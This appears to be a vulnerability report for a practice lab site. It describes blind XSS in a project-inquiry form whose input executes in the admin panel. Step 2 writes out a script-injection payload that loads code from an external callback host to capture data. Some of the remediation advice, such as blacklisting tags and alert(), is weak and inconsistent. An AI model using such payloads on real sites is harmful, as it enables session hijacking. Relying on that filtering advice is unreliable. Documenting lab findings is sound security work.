## Title
Blind XSS - Freelance Full-Stack Developer
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://freelance.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
The project inquiry form accepts user-controlled input in fields such as Full Name, Phone, and Message. The submitted content is stored and later displayed in the administrative inquiry panel without proper output encoding. An attacker can submit a malicious script that executes when an administrator views the stored inquiry. This is a Blind XSS vulnerability because the script execution occurs in a separate privileged user's browser, and the attacker receives the execution evidence through an external XSS callback service.

## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->

1.Open the affected website and navigate to the Contact section.
2.Enter an XSS payload into the Full Name, Phone, or Message field. The payload used in this test referenced an external XSS callback:"><script src=https://xss.report/c/akarshit></script>
3.Fill in the required fields with valid test data and submit the project inquiry.
4.Verify that the website displays the successful inquiry submission message.
5.Log in to the lab's administrative interface at: https://freelance.pwnedbox.site/admin/login.php
6.Open the submitted inquiry from the admin panel.
7.Observe the stored payload executing in the administrator's browser and check the XSS callback dashboard for captured data.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
Image 1:
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/b01e7427-8b25-47c4-97d1-5f334e8f36f1" />

Image 2:
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/4022813e-4d84-4017-ac32-5d0b94b39ca6" />

Image 3:
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/c127e619-93b1-444f-9e2b-76eefc1e83ac" />

Image 4:
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/dd237428-a7ff-482a-85f4-fc2225e0392f" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
1.It allows attackers to hijack user session

2.It potentially leads to full account takeover

3.It allows to perform unauthorized actions within the vulnerable application


## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1.Filter out HTML tags like: <script>, <img>, <svg> from the Report Name field before saving anything to the database

2.Filter out JavaScript methods like: alert(), confirm(), prompt() so even if a tag slips through the method won't execute

3.If you're using PHP then use htmlspecialchars() function before rendering any user input back to the page

4.Use Cloudflare as they have so many WAF rules that almost all XSS payloads will be blocked automatically before even reaching the server
